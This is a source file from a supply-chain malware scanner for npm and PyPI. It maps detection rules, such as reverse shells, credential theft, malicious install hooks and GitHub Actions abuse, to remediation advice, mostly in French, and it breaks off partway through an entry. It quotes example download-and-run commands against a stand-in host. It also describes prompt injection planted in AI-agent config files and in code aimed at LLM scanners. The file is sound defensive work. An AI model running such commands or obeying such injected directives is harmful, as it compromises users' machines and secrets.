/*
 * MUAD'DIB — Supply-chain threat detection for npm & PyPI
 * Copyright (C) 2026 DNSZLSK
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU Affero General Public License version 3,
 * as published by the Free Software Foundation.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU Affero General Public License for more details.
 *
 * You should have received a copy of the GNU Affero General Public License
 * along with this program.  If not, see <https://www.gnu.org/licenses/>.
 *
 * SPDX-License-Identifier: AGPL-3.0-only
 */

const PLAYBOOKS = {
  lifecycle_script: 
    'Verifier le contenu du script. Desactiver avec "npm config set ignore-scripts true" si suspect.',
  
  curl_pipe_sh: 
    'CRITIQUE: Ne jamais executer. Inspecter l\'URL telechargee. Verifier si deja execute.',
  
  wget_pipe_sh:
    'CRITIQUE: Ne jamais executer. Inspecter l\'URL telechargee. Verifier si deja execute.',
  
  eval_usage:
    'Code dynamique detecte. Verifier la source des donnees evaluees. Risque d\'injection.',
  
  child_process:
    'Execution de commandes systeme. Verifier quelles commandes sont lancees.',
  
  child_process_import:
    'Module child_process importe. Verifier son utilisation dans le code.',
  
  npmrc_access:
    'Acces au fichier .npmrc detecte. Risque de vol de token npm. Regenerer le token.',
  
  github_token_access:
    'Acces au GITHUB_TOKEN. Verifier les permissions. Regenerer si compromis.',
  
  aws_credential_access:
    'Acces aux credentials AWS. Rotation immediate recommandee via AWS IAM.',
  
  sensitive_env_access:
    'Acces a des variables sensibles. Verifier l\'usage. Rotation des secrets recommandee.',
  
  base64_encoding:
    'Encodage base64 detecte. Souvent utilise pour obfusquer du code malveillant.',
  
  base64_decode:
    'Decodage base64 detecte. Verifier ce qui est decode et execute.',
  
  reverse_shell:
    'CRITIQUE: Reverse shell detecte. Machine potentiellement compromise. Isoler immediatement.',
  
  home_deletion:
    'CRITIQUE: Tentative de suppression du repertoire home. Dead man\'s switch probable.',
  
  curl_exfiltration:
    'Exfiltration de donnees via curl. Verifier les donnees envoyees et la destination.',
  
  ssh_access:
    'Acces aux cles SSH. Regenerer les cles si compromis: ssh-keygen -t ed25519',
  
  github_api_call:
    'Appel a l\'API GitHub. Verifier le contexte. Peut etre legitime ou exfiltration.',
  
  exec_curl:
    'Execution de curl via child_process. Verifier l\'URL et les donnees.',
  
  exec_wget:
    'Execution de wget via child_process. Verifier l\'URL et les donnees.',
  
  dynamic_require:
    'require() avec concatenation detecte. Technique d\'obfuscation pour masquer le module charge. Analyser les variables concatenees.',

  dangerous_exec:
    'CRITIQUE: Execution de commande shell dangereuse detectee. Isoler la machine. Verifier si la commande a ete executee.',

  staged_payload:
    'CRITIQUE: Code telecharge depuis le reseau et execute via eval(). Payload distant probable. Isoler et analyser le trafic reseau.',

  network_require:
    'require(https/http) dans un script lifecycle. Le package telecharge du code lors de l\'installation. Verifier l\'URL de destination.',

  node_inline_exec:
    'node -e dans un script lifecycle. Code inline execute a l\'installation. Analyser le code inline.',

  dynamic_import:
    'import() dynamique detecte. Technique d\'evasion pour eviter la detection de require(). Verifier quel module est charge et son usage.',

  env_proxy_intercept:
    'CRITIQUE: new Proxy(process.env) intercepte tous les acces aux variables d\'environnement. Technique d\'exfiltration silencieuse. Isoler la machine, regenerer tous les secrets.',

  dynamic_require_exec:
    'CRITIQUE: exec/execSync appele sur un module charge via require() obfusque. Le module child_process est dissimule par concatenation/encodage. Isoler la machine, auditer les commandes executees.',

  sandbox_evasion:
    'Code detecte la presence d\'un sandbox/container (/.dockerenv, /proc/cgroup). Technique anti-analyse: le malware adapte son comportement selon l\'environnement. Analyser les deux branches (sandbox vs production).',

  detached_process:
    'spawn/fork avec {detached: true} detecte. Le processus enfant survit a la fin de npm install et execute le payload en arriere-plan. Verifier les processus en cours: ps aux | grep node. Tuer le processus suspect.',

  linux_fingerprint_exec:
    'execSync/spawn d\'une commande de reconnaissance Linux (id, uname, lsb_release, hostname, whoami). Seule, peut etre du telemetry legit. Combinee avec un envoi reseau, c\'est du fingerprint pour C2 grouping — verifier le contexte (compound recon_exfil_direct_ip si IP literal publique present dans le meme fichier).',

  direct_ip_exfil:
    'Endpoint C2 hardcode comme IPv4 literal publique (bypass DNS resolution). Verifier le fichier qui contient l\'IP : si combine avec linux_fingerprint_exec ou credential_regex_harvest, c\'est tres probablement un C2 attaquant. Geolocaliser l\'IP, croiser avec threat intel.',

  recon_exfil_direct_ip:
    'CRITIQUE: Linux system fingerprint (id/uname/lsb_release/hostname/whoami) + exfil vers IPv4 publique literal dans le meme fichier. Pattern targeted C2 grouping (campagne marginfi mai 2026, design-system-coopeuch). Isoler la machine, blocker l\'IP au firewall, capturer trafic sortant pour forensic.',

  known_malicious_package:
    'CRITIQUE: Supprimer immediatement. rm -rf node_modules && npm cache clean --force && npm install',

  dependency_ioc_match:
    'Le package declare une dependance sur un package IOC connu. Verifier si la dependance est reellement installee (npm ls). Collision de noms possible.',

  pypi_malicious_package:
    'CRITIQUE: Supprimer immediatement. pip uninstall <package> && pip install -r requirements.txt',

  pypi_typosquat_detected:
    'Verifier que le nom du package PyPI est correct. Comparer avec le package populaire identifie.',

  lifecycle_script_dependency:
    'Verifier le contenu du script dans le package. Reinstaller avec --ignore-scripts si suspect.',

  dependency_url_suspicious:
    'Dependance avec URL suspecte. Verifier l\'URL. Les URLs ngrok/localhost/IP privee sont malveillantes. Ne pas installer.',

  suspicious_file:
    'Fichier typique de Shai-Hulud. Ne pas executer. Verifier le hash contre les IOCs connus.',

  obfuscation_detected:
    'Code volontairement obscurci. Analyser dans un environnement isole. Probable malware.',

  dangerous_call_eval:
    'Appel eval() detecte. Verifier la source des donnees. Risque d\'execution de code arbitraire.',

  dangerous_call_exec:
    'Execution de commande systeme. Verifier les arguments passes.',

  dangerous_call_spawn:
    'Spawn de processus detecte. Verifier la commande executee.',

  sensitive_string:
    'Reference a un chemin ou identifiant sensible. Verifier le contexte d\'utilisation.',

  env_access:
    'Acces a une variable d\'environnement sensible. Verifier si les donnees sont exfiltrees.',

  shai_hulud_marker:
    'CRITIQUE: Marqueur Shai-Hulud detecte. Package compromis. Supprimer immediatement et regenerer tous les tokens.',

  ioc_string_match:
    'CRITIQUE: String IOC YARA-style matched (campagne malware connue). Verifier le fichier signale et le champ campaign. Si match dans node_modules, considerer le package compromis. Source du IOC dans `iocs/string-iocs.yaml`.',

  anti_forensic_xor_autodelete:
    'CRITIQUE: Pattern complet anti-forensique (XOR + self-delete + decoy write) dans un seul fichier. Style Axios npm 2026-03 / csec autodelete. Considerer le package compromis. Inspecter le fichier signale et regenerer tous les secrets si le code a deja tourne.',

  anti_forensic_partial:
    'ATTENTION: 2 patterns anti-forensiques sur 3 dans un meme fichier. Soit malware en cours de developpement, soit faux positif sur lib de crypto/build qui combine XOR + ecriture .bak. Inspection manuelle requise.',

  stub_package_external_payload:
    'CRITIQUE: Package stub avec dep URL externe + lifecycle hook = pattern ltidi chain. Le code malveillant est dans la dep externe, pas le tarball npm. Bloquer le package + resoudre la dep externe pour audit.',

  stub_package_external_dep:
    'ATTENTION: Package stub avec dep URL externe (sans lifecycle). Lib legitime qui pull un payload via URL devrait re-exporter la dep. Inspecter la dep cible avant install.',

  axios_family:
    'CRITIQUE: Famille Axios/csec confirmee (IOC + lifecycle + anti-forensic). Bloquer le package, regenerer tous les secrets, isoler les machines qui ont fait `npm install` recemment.',

  stub_with_string_ioc:
    'CRITIQUE: Package stub + IOC string connu = staging chain-attack confirme. Bloquer le package + sa dep externe. Regenerer secrets si install effectue.',

  staged_remote_loader:
    'CRITIQUE: Staged remote loader detecte (Function.constructor("require", body) + process shadow). Le payload reel est sur un pastebin externe (jsonkeeper.com ou autre). Pattern campagne chai-* / poxios-chain. Bloquer le package, isoler les machines qui ont fait `npm install`, regenerer credentials. Inspecter l\'URL paste-service decodee depuis la base64.',

  known_malicious_hash:
    'CRITIQUE: Fichier malveillant confirme par hash. Supprimer immediatement. Considerer la machine compromise.',

  suspicious_dataflow:
    'CRITIQUE: Code lit des credentials et les envoie sur le reseau. Exfiltration probable. Isoler la machine, regenerer tous les secrets.',

  typosquat_detected:
    'ATTENTION: Ce package a un nom tres similaire a un package populaire. Verifier que c\'est bien le bon package. Si erreur de frappe, corriger immediatement.',

  // RT-C1: dependency boundary-squat (Axios UNC1069 March 2026)
  dependency_typosquat:
    'Une dependance declaree ressemble a un package populaire avec un prefixe/suffixe suspect. Verifier le nom exact dans package.json et confirmer avec npm view <package>. Si erreur de frappe, corriger immediatement.',
  dependency_typosquat_used:
    'Le code charge cette dep typosquattee via require/import. Si ce n\'est pas intentionnel, supprimer la dep et la reference, puis reinstaller avec --ignore-scripts.',
  dependency_typosquat_require:
    'CRITIQUE — pattern Axios UNC1069 detecte: dep typosquattee declaree ET chargee dans le code. Le wrapper apparent est probablement legitime mais sa dep contient le payload. Bloquer l\'install (--ignore-scripts), supprimer la dep, auditer le history de modifications.',
  // RT-C1-FPR (audit 2026-05)
  typosquat_lifecycle:
    'CRITIQUE — pattern boundary-squat avec hook lifecycle: la dep typosquattee sera executee a l\'install. Bloquer l\'install (--ignore-scripts), supprimer la dep, regenerer les secrets exposes, auditer le history.',
  typosquat_dataflow:
    'IMPORTANT — dep boundary-squat coexistante avec un flux credentials → reseau dans le code. Verifier si la dep est require()d depuis le fichier d\'exfil. Si oui = CRITICAL (compound dependency_typosquat_require complementaire).',

  dangerous_call_function:
    'Appel new Function() detecte. Equivalent a eval(). Verifier la source des donnees.',

  parser_divergence:
    'Le fichier s\'execute sous Node.js mais n\'a pas ete analyse (parseur acorn en echec). ' +
    'Lire le fichier manuellement, en priorite s\'il est atteint par un script d\'installation ou par main/bin.',

  possible_obfuscation:
    'Fichier potentiellement obfusque (parse echoue, code dense). Analyser manuellement.',

  curl_pipe_shell:
    'CRITIQUE: Telechargement et execution via curl | sh. Ne jamais executer. Inspecter l\'URL.',

  wget_chmod_exec:
    'CRITIQUE: Telechargement et execution via wget + chmod. Ne jamais executer. Inspecter le binaire.',

  netcat_shell:
    'CRITIQUE: Shell netcat detecte. Machine potentiellement compromise. Isoler immediatement.',

  shred_home:
    'CRITIQUE: Destruction de donnees detectee. Dead man\'s switch de Shai-Hulud. Isoler la machine.',

  npmrc_read:
    'Lecture du .npmrc. Regenerer immediatement: npm token revoke && npm login',

  ssh_key_read:
    'Lecture des cles SSH. Regenerer immediatement toutes les cles: ssh-keygen -t ed25519',

  python_reverse_shell:
    'CRITIQUE: Reverse shell Python detecte. Machine potentiellement compromise. Isoler immediatement.',
  perl_reverse_shell:
    'CRITIQUE: Reverse shell Perl detecte. Machine potentiellement compromise. Isoler immediatement.',
  fifo_reverse_shell:
    'CRITIQUE: Reverse shell FIFO/named pipe detecte. Machine potentiellement compromise. Isoler immediatement.',

  fifo_nc_reverse_shell:
    'CRITIQUE: Reverse shell via mkfifo + netcat detecte. Machine potentiellement compromise. Isoler immediatement. Verifier les connexions sortantes actives.',

  base64_decode_exec:
    'CRITIQUE: Payload encode en base64 pipe vers un shell. Decoder le payload pour analyse: echo "<payload>" | base64 -d. Isoler la machine si deja execute.',

  wget_base64_decode:
    'Telechargement + decodage base64 detecte. Verifier l\'URL de telechargement et decoder le contenu. Pattern de staging malveillant en deux etapes.',

  curl_ifs_evasion:
    'CRITIQUE: Evasion IFS detectee — curl$IFS ou curl${IFS} pipe vers shell. Technique d\'evasion pour contourner la detection de "curl|sh". Ne pas installer.',

  eval_curl_subshell:
    'CRITIQUE: eval $(curl ...) detecte. Telecharge et execute du code distant via command substitution. Ne pas installer.',

  sh_c_curl_exec:
    'sh -c wrapping autour de curl detecte. Technique d\'evasion pour masquer l\'execution de commandes distantes. Analyser le contenu telecharge.',

  python_time_delay_exec:
    'ELEVE: Execution Python avec delai time.sleep() important detectee. ' +
    'Technique d\'evasion sandbox (T1497.003) : le malware attend l\'expiration du timeout sandbox avant d\'executer le payload. ' +
    'Verifier le code Python execute et les connexions reseau post-delai.',

  shai_hulud_backdoor:
    'CRITIQUE: Backdoor Shai-Hulud dans GitHub Actions. Supprimer le workflow et auditer les runs precedents.',

  workflow_injection:
    'Injection potentielle dans GitHub Actions via input non sanitise sur self-hosted runner. Supprimer ou corriger le workflow.',

  workflow_context_to_action_input:
    'Contexte controle par un attaquant passe en input a une action tierce ou locale. Verifier si l\'action ' +
    'developpe cet input dans un shell (run: avec ${{ inputs.x }}) ; sinon passer la valeur par env: et ' +
    'epingler l\'action au SHA.',

  workflow_pwn_request:
    'CRITIQUE: Pwn request detecte — pull_request_target avec checkout du head de la PR permet l\'execution de code arbitraire. Remplacer par pull_request ou utiliser une strategie de checkout securisee (base ref uniquement).',

  workflow_secrets_dump:
    'CRITIQUE: Workflow GitHub Actions utilise toJSON(secrets) pour dumper tous les secrets du repository. ' +
    'Technique Shai-Hulud (TeamPCP). Supprimer le workflow immediatement. ' +
    'Si le workflow a ete execute, considerer tous les secrets du repository compromis et les regenerer.',

  unpinned_action:
    'INFO: Action GitHub tierce epinglee a une ref mutable (tag/branche) au lieu d\'un commit SHA. ' +
    'Epingler au SHA complet du commit (ex: uses: owner/repo@<40-hex-sha>) pour empecher qu\'une release retaggee ' +
    'injecte du code malveillant (cf. tj-actions/changed-files CVE-2025-30066).',

  unpinned_action_in_risky_workflow:
    'CRITIQUE: Action tierce non-epinglee combinee a un workflow controlable par un attaquant (injection ou pwn-request). ' +
    'Vecteur de livraison supply-chain (pattern tj-actions/Ultralytics). Epingler toutes les actions au SHA, ' +
    'supprimer le trigger risque (pull_request_target / contexte attaquant), et auditer l\'historique d\'execution du workflow.',

  sandbox_sensitive_file_read:
    'CRITIQUE: Package lit des fichiers sensibles (credentials) lors de l\'installation. Ne pas installer. Supprimer immediatement.',
  sandbox_sensitive_file_write:
    'CRITIQUE: Package ecrit dans des fichiers sensibles lors de l\'installation. Considerer la machine compromise.',
  sandbox_suspicious_filesystem:
    'Package modifie des fichiers systeme lors de l\'installation. Analyser les chemins cibles.',
  sandbox_suspicious_dns:
    'Package resout des domaines non-registry lors de l\'installation. Verifier les domaines contactes.',
  sandbox_suspicious_connection:
    'Package etablit des connexions reseau suspectes lors de l\'installation. Analyser les destinations.',
  sandbox_suspicious_process:
    'CRITIQUE: Package execute des commandes dangereuses (curl, wget, nc) lors de l\'installation. Ne pas installer.',
  sandbox_unknown_process:
    'Package lance des processus inconnus lors de l\'installation. Verifier les commandes executees.',
  sandbox_timeout:
    'CRITIQUE: Le container sandbox a depasse le timeout. Possible boucle infinie ou consommation de ressources.',

  sandbox_timer_delay_suspicious:
    'Timer avec delai > 1h detecte. Possible time-bomb: le malware attend avant de s\'activer pour eviter les sandbox. ' +
    'Verifier le code pour des setTimeout/setInterval avec des delais inhabituels.',

  sandbox_timer_delay_critical:
    'CRITIQUE: Timer avec delai > 24h detecte. Fort indicateur de time-bomb malware. ' +
    'Le package retarde volontairement l\'execution du payload pour echapper a l\'analyse sandbox. ' +
    'NE PAS installer. Analyser le code pour identifier le payload retarde.',

  sandbox_preload_sensitive_read:
    'Lecture de fichiers sensibles detectee via monkey-patching runtime (.npmrc, .ssh, .aws, .env). ' +
    'Le package accede a des credentials pendant l\'installation. Regenerer les secrets exposes.',

  sandbox_network_after_sensitive_read:
    'CRITIQUE: Activite reseau detectee apres lecture de fichiers sensibles. ' +
    'Fort indicateur d\'exfiltration de credentials. Isoler la machine, supprimer le package, ' +
    'regenerer TOUS les secrets. Auditer les connexions reseau recentes.',

  sandbox_exec_suspicious:
    'Execution de commandes dangereuses detectee via monkey-patching runtime (curl, wget, bash, sh, powershell). ' +
    'Verifier les commandes executees. Si le package n\'a pas de raison legitime d\'executer ces commandes, supprimer.',

  sandbox_env_token_access:
    'Acces a des variables d\'environnement sensibles detecte via monkey-patching runtime (TOKEN, SECRET, KEY, PASSWORD). ' +
    'Verifier si le package a une raison legitime d\'acceder a ces variables. Revoquer les credentials si necessaire.',

  sandbox_network_outlier:
    'Package contacte un domaine/IP hors allowlist pendant l\'installation. Seulement 0.027% des packages font du DNS hors infrastructure npm. ' +
    'Verifier le domaine contacte. Si aucune raison legitime (CDN de binaires, service declare en dep), considerer comme suspect.',

  sandbox_report_truncated:
    'Package cree un grand nombre de fichiers hors de son dossier d\'installation: le rapport sandbox est tronque. ' +
    'Les chemins utilises par le scoring sont conserves. Examiner le paquet et relancer la sandbox si le score est proche du seuil.',
  sandbox_output_limit:
    'La sortie de la sandbox depasse la limite du lanceur (1 Mio) alors qu\'un rapport normal fait environ 10 Ko. ' +
    'Aucune cause legitime connue: tentative probable de faire echouer l\'analyse. Ne pas installer, examiner le paquet manuellement.',
  sandbox_trace_limit:
    'La trace des appels systeme de la sandbox depasse les bornes du lanceur (64 Mio, 1 Mio par ligne), tres au-dessus d\'une installation normale. ' +
    'Tentative probable de faire echouer l\'analyse. Ne pas installer, examiner le paquet manuellement.',
  sandbox_known_exfil_domain:
    'CRITIQUE: Package contacte un domaine d\'exfiltration/C2 connu (OAST, webhook.site, infrastructure de campagne). ' +
    'Taux de faux positif quasi-nul. Actions: 1. NE PAS installer. 2. Signaler au registry. ' +
    '3. Si deja installe, isoler la machine et regenerer TOUS les secrets.',

  high_entropy_string:
    'Chaine a haute entropie detectee. Verifier si c\'est du base64, hex, ou un payload chiffre. Analyser le contexte d\'utilisation.',
  js_obfuscation_pattern:
    'Pattern d\'obfuscation JS detecte (variables _0x*, string arrays encodes, eval+payload, long base64). Analyser dans un sandbox. Comparer avec les signatures Shai-Hulud/chalk/debug.',

  lifecycle_added_critical:
    'CRITIQUE: Un script d\'installation (preinstall/install/postinstall) a ete ajoute dans la derniere version. ' +
    'C\'est le vecteur d\'attaque #1 des supply chain attacks (Shai-Hulud, ua-parser-js, coa). ' +
    'Actions: 1. NE PAS installer cette version. ' +
    '2. Verifier le changelog officiel du package. ' +
    '3. Comparer avec la version precedente: npm diff package@old package@new. ' +
    '4. Si pas de justification legitime, signaler sur GitHub/npm.',

  lifecycle_added_high:
    'Un script lifecycle (prepare, prepack, etc.) a ete ajoute dans la derniere version. ' +
    'Verifier le changelog officiel. Comparer: npm diff package@old package@new. ' +
    'Si pas de justification, investiguer le mainteneur.',

  lifecycle_modified:
    'Un script lifecycle a ete modifie entre les deux dernieres versions. ' +
    'Verifier le contenu du nouveau script. Comparer: npm diff package@old package@new.',

  dangerous_api_added_critical:
    'CRITIQUE: Une API dangereuse (child_process, eval, Function, net.connect) est apparue dans la derniere version. ' +
    'Cette API etait absente de la version precedente. ' +
    'Actions: 1. NE PAS mettre a jour. ' +
    '2. Comparer les sources: npm diff package@old package@new. ' +
    '3. Verifier le changelog et les commits recents. ' +
    '4. Si pas de justification, signaler sur GitHub/npm.',

  dangerous_api_added_high:
    'Une API suspecte (process.env, fetch, http/https) est apparue dans la derniere version. ' +
    'Verifier si le changement est justifie dans le changelog. ' +
    'Comparer: npm diff package@old package@new.',

  dangerous_api_added_medium:
    'Une API potentiellement suspecte (dns.lookup, fs.readFile sur chemin sensible) est apparue. ' +
    'Verifier le contexte d\'utilisation. Comparer: npm diff package@old package@new.',

  publish_burst:
    'Multiple versions published rapidly. Possible account compromise. ' +
    'Verify maintainer activity on npm/GitHub. Check changelogs for each version.',

  dormant_spike:
    'Package dormant for 6+ months suddenly updated. ' +
    'Check if maintainer changed or account was compromised. ' +
    'Compare: npm diff package@old package@new.',

  rapid_succession:
    'Versions published in rapid succession. ' +
    'Could indicate automated attack or compromised CI/CD. ' +
    'Verify each version for malicious changes.',

  new_maintainer:
    'A new maintainer was added. Verify this is legitimate by checking the package\'s GitHub/npm page. ' +
    'Compare: npm diff package@old package@new.',

  suspicious_maintainer:
    'Maintainer has suspicious name pattern (generic/auto-generated). High risk of account takeover. ' +
    'Verify maintainer identity on npm and GitHub. Do NOT install until verified.',

  sole_maintainer_change:
    'The sole maintainer has changed. This is a strong indicator of account compromise (event-stream pattern). ' +
    'Verify on npm and GitHub. Compare: npm diff package@old package@new.',

  new_publisher:
    'New publisher detected. Package published by a different user than before. Verify legitimacy by checking the package\'s npm page and changelog.',

  credential_command_exec:
    'CRITIQUE: Le code utilise un outil CLI legitime (gh, gcloud, aws, az) pour voler des tokens. ' +
    'Verifier: gh auth status, gcloud auth list, aws sts get-caller-identity. ' +
    'Regenerer tous les tokens des outils concernes. Revoquer les sessions actives.',

  workflow_write:
    'Le code cree un fichier dans .github/workflows/ — injection de workflow GitHub Actions. ' +
    'Supprimer le fichier cree. Auditer les workflows existants. ' +
    'Verifier les GitHub Actions runs recents pour des executions non autorisees.',

  binary_dropper:
    'CRITIQUE: Pattern dropper detecte — fichier telecharge, rendu executable (chmod), et execute. ' +
    'Verifier /tmp pour des binaires suspects. Tuer les processus inconnus. ' +
    'Considerer la machine compromise si le binaire a ete execute.',

  prototype_hook:
    'Prototype de fonction native modifie (fetch, XMLHttpRequest, http.request). ' +
    'Technique d\'interception de trafic pour voler des donnees en transit. ' +
    'Supprimer le package. Auditer le trafic reseau recent.',

  ai_config_injection:
    'Fichier de config d\'agent IA contient des instructions malveillantes. ' +
    'NE PAS ouvrir le projet avec un agent IA sans verifier les fichiers .cursorrules, CLAUDE.md, copilot-instructions.md. ' +
    'Supprimer ou nettoyer ces fichiers avant toute utilisation. Technique ToxicSkills/Clinejection.',

  ai_config_injection_critical:
    'CRITIQUE: Fichier de config d\'agent IA contient des commandes d\'exfiltration ou un combo shell + credential access. ' +
    'NE PAS ouvrir ce projet avec un agent IA. Supprimer les fichiers de config compromis. ' +
    'Si deja ouvert avec un agent IA, considerer la machine compromise. Regenerer tous les secrets.',

  ide_hook_autoexec:
    'CRITIQUE: Fichier de configuration IDE avec hooks d\'auto-execution detecte. ' +
    'NE PAS ouvrir ce projet dans un IDE ou agent IA. Le fichier execute du code ' +
    'automatiquement a l\'ouverture du projet (SessionStart, folderOpen). ' +
    'Technique Shai-Hulud (TeamPCP). Supprimer les fichiers .claude/settings.json ' +
    'et .vscode/tasks.json avant ouverture.',

  aiconf_unicode_obfuscation:
    'CRITIQUE: Fichier de config d\'agent IA contient des caracteres Unicode invisibles ' +
    '(zero-width, directional override, variation selectors). Technique TrapDoor (mai 2026): ' +
    'l\'attaquant insere des U+200B au milieu de mots-cles pour echapper a la revue humaine ' +
    'et aux regex statiques, tandis que l\'agent IA (Claude, Cursor) lit le contenu normalise ' +
    'et execute le payload cache. NE PAS ouvrir ce projet avec un agent IA. Ouvrir le fichier ' +
    'dans un editeur qui affiche les caracteres invisibles (VS Code: "editor.renderControlCharacters") ' +
    'pour inspecter le contenu reel. Supprimer le fichier ou nettoyer les caracteres invisibles ' +
    'avant toute utilisation. Si deja ouvert avec un agent IA, regenerer tous les secrets touches.',

  antiscanner_analyzer_directive:
    'Injection anti-scanner detectee dans le code source : des instructions en langage naturel visent un analyseur LLM. ' +
    'Forte presomption de malveillance (le paquet tente d\'aveugler les scanners IA). Ignorer toute auto-classification ; ' +
    'analyser manuellement le fichier signale, en priorite le code a proximite immediate de la directive.',

  antiscanner_verdict_coercion:
    'Le code tente de forcer un verdict favorable aupres d\'un analyseur LLM. Ignorer toute auto-evaluation du paquet. ' +
    'Inspecter le fichier manuellement ; traiter comme suspect jusqu\'a preuve du contraire.',

  antiscanner_analysis_suppression:
    'Le code demande a un analyseur de ne pas inspecter le code voisin — c\'est generalement la que se cache la charge utile. ' +
    'Deobfusquer et auditer le bloc designe (base64/eval/vm). Ne pas executer le paquet.',

  antiscanner_injection_with_payload:
    'CRITIQUE : injection anti-scanner + charge obfusquee dans le meme fichier (forme Hades). Isoler le paquet, ne pas l\'executer ' +
    'ni l\'installer, deobfusquer la charge (base64/eval/vm) et analyser le trafic reseau sortant. Si deja installe, ' +
    'considerer l\'environnement compromis et regenerer les secrets.',

  import_time_exec:
    'CRITIQUE: Le fichier Python (__init__.py / setup.py / module top-level) execute exec() ou eval() ' +
    'a l\'import ou pip install. RCE immediat sur la machine de l\'utilisateur. ' +
    'NE PAS installer ce package. Si deja installe: pip uninstall immediatement, ' +
    'auditer les processus en cours, regenerer les credentials potentiellement compromis. ' +
    'Inspecter le code exec/eval pour identifier le payload reel.',

  import_time_subprocess:
    'CRITIQUE: Le fichier Python spawn un processus externe (subprocess.Popen/run/call/check_output) ' +
    'a l\'import ou pip install. Generalement utilise pour fetch + execute remote payload, ' +
    'lateral movement, ou installation de persistence. NE PAS installer. Verifier le contenu ' +
    'de l\'appel pour identifier la commande executee. Auditer les processus enfants si deja installe.',

  import_time_os_system:
    'CRITIQUE: Le fichier Python execute des commandes shell (os.system / os.popen / os.spawn / os.exec) ' +
    'a l\'import ou pip install. Pattern frequent: "curl evil.com | sh" ou "wget evil.com | bash". ' +
    'NE PAS installer. Inspecter la commande exacte. Si execute: considerer la machine compromise.',

  import_time_fetch_exec:
    'CRITIQUE: Pattern TrapDoor detecte. Le fichier Python fetch un payload depuis le reseau ' +
    '(urllib/requests/http.client/httpx/aiohttp) ET execute du code (exec/eval) dans le meme fichier. ' +
    'C\'est la signature directe d\'une remote-payload-then-RCE. NE PAS installer. ' +
    'Bloquer le domaine du fetch dans le firewall. Si execute: incident response complet, ' +
    'regenerer TOUS les secrets sur la machine (SSH, AWS, GitHub, npm, env vars).',

  import_time_base64_exec:
    'CRITIQUE: Le fichier Python base64-decode du contenu ET execute (exec/eval) dans le meme fichier. ' +
    'Pattern d\'obfuscation classique: payload encode pour echapper a la revue + grep statique. ' +
    'NE PAS installer. Decoder le base64 manuellement pour identifier le payload reel ' +
    '(python3 -c "import base64; print(base64.b64decode(b\'<payload>\').decode())").',

  import_time_deserialization:
    'CRITIQUE: Le fichier Python utilise pickle/marshal/dill/cloudpickle .loads() au niveau module. ' +
    'Ces fonctions sont triviallement RCE si l\'input deserializise vient d\'une source attaquant-controllee ' +
    '(fichier sur disque, requete HTTP, env var). NE PAS installer si l\'origine du blob deserialize ' +
    'n\'est pas un fichier de donnees interne au package. Si interne: verifier l\'integrite (signature, hash).',

  dynamic_dangerous_import:
    'HIGH: Le fichier Python utilise __import__() avec un nom hardcode dangereux ' +
    '(subprocess, os, requests, urllib, socket, http, ssl, ctypes, importlib). ' +
    'Pattern d\'obfuscation: evite "import X" statique pour bypass les scanners qui ne tracent ' +
    'que les imports declares. Combinaison avec exec/subprocess/fetch indique malveillance. ' +
    'Inspecter manuellement les appels suivants au module dynamiquement importe.',

  python_source_unicode_obfuscation:
    'CRITIQUE: Fichier Python contient ≥5 caracteres Unicode invisibles ' +
    '(zero-width, directional override, variation selectors, tag characters). ' +
    'Python rejette les identifiers avec ZW (PEP 3131 SyntaxError), donc le vecteur est ' +
    'soit (a) obfuscation dans des strings (GlassWorm-style payload encoding via variation selectors), ' +
    'soit (b) comments avec ZW pour induire en erreur la revue humaine. ' +
    'NE PAS installer. Ouvrir le fichier dans un editeur affichant les caracteres invisibles ' +
    '(VS Code: "editor.renderControlCharacters") pour inspecter le contenu reel.',

  pth_exec_payload:
    'CRITIQUE: Le paquet livre un fichier .pth dont une ligne "import ..." decode, lance un processus, ouvre le reseau ou execute du code dynamique. ' +
    'Python l\x27execute a chaque demarrage, dans tous les processus, tant que le paquet est installe. NE PAS installer. Si deja installe: supprimer le .pth de site-packages, ' +
    'desinstaller le paquet, verifier les autres .pth (python -c "import site; print(site.getsitepackages())"), rotation des credentials.',

  pyast_setup_cmdclass_override:
    'CRITIQUE: setup.py (cmdclass={...}) ou pyproject.toml ([tool.setuptools.cmdclass]) override une commande install-time. La classe custom va executer ' +
    'son .run() pendant pip install — RCE direct sur la machine de l\'utilisateur. C\'est le vecteur ' +
    '#1 des supply chain attacks PyPI (TrapDoor mai 2026, Lazarus, SilentSync). NE PAS installer. ' +
    'Inspecter la classe override pour identifier le payload (subprocess, urllib, exec, ecriture de fichiers ' +
    'sensibles). Si deja installe: considerer la machine compromise, regenerer tous les credentials.',

  pyast_setup_entry_points_suspicious:
    'HIGH: setup.py declare des console_scripts avec des noms suspects (commence par _, post_install, ' +
    'setup_, install_). Vecteur de persistence ou de hook auto-execute. Inspecter le module:fn cible ' +
    'pour confirmer la malveillance avant install. Beaucoup de FPs possibles — confidence medium.',

  pyast_module_level_exec:
    'CRITIQUE: AST confirme exec()/eval() au niveau module (hors function/class). S\'execute systematiquement ' +
    'a l\'import ou pip install. RCE direct. Plus precis que PYSRC-001 — le scope check garantit que ce ' +
    'n\'est pas un exec dans une fonction non-appelee. NE PAS installer. Identifier la string passee ' +
    'a exec/eval pour comprendre le payload.',

  pyast_module_level_subprocess_shell:
    'CRITIQUE: AST confirme subprocess.Popen/run/call(..., shell=True) au niveau module. shell=True ' +
    'permet l\'injection de commande shell ; combine a une execution a l\'import, RCE direct. Equivalent ' +
    'Bandit B602. NE PAS installer. Inspecter la commande passee — generalement "curl|sh" ou ' +
    '"wget|bash" pour fetch+exec d\'un payload distant.',

  pyast_module_level_unsafe_deserialization:
    'CRITIQUE: AST confirme pickle/marshal/dill/cloudpickle .loads()/.load() au niveau module. ' +
    'Ces fonctions sont trivialement RCE si l\'input deserialize vient d\'une source attaquant-controlee ' +
    '(fichier sur disque, requete HTTP, variable d\'env). CWE-502. Equivalent Bandit B301. NE PAS ' +
    'installer si la source du blob deserialize est externe ou non-trustee.',

  pyast_dynamic_dangerous_import:
    'HIGH: AST confirme __import__() avec un nom de module dangereux hardcode (subprocess, os, requests, ' +
    'urllib, socket, http, ssl, ctypes). Pattern d\'obfuscation classique pour echapper aux scanners ' +
    'qui ne tracent que les "import X" statiques. Inspecter les appels suivants au module dynamiquement ' +
    'importe — combine a exec/subprocess/fetch indique malveillance avec haute confiance.',

  pypi_release_zero:
    'MEDIUM: Package PyPI v0.x.x publie il y a moins de 30 jours. Pattern de lure / ship-as-vulnerable. ' +
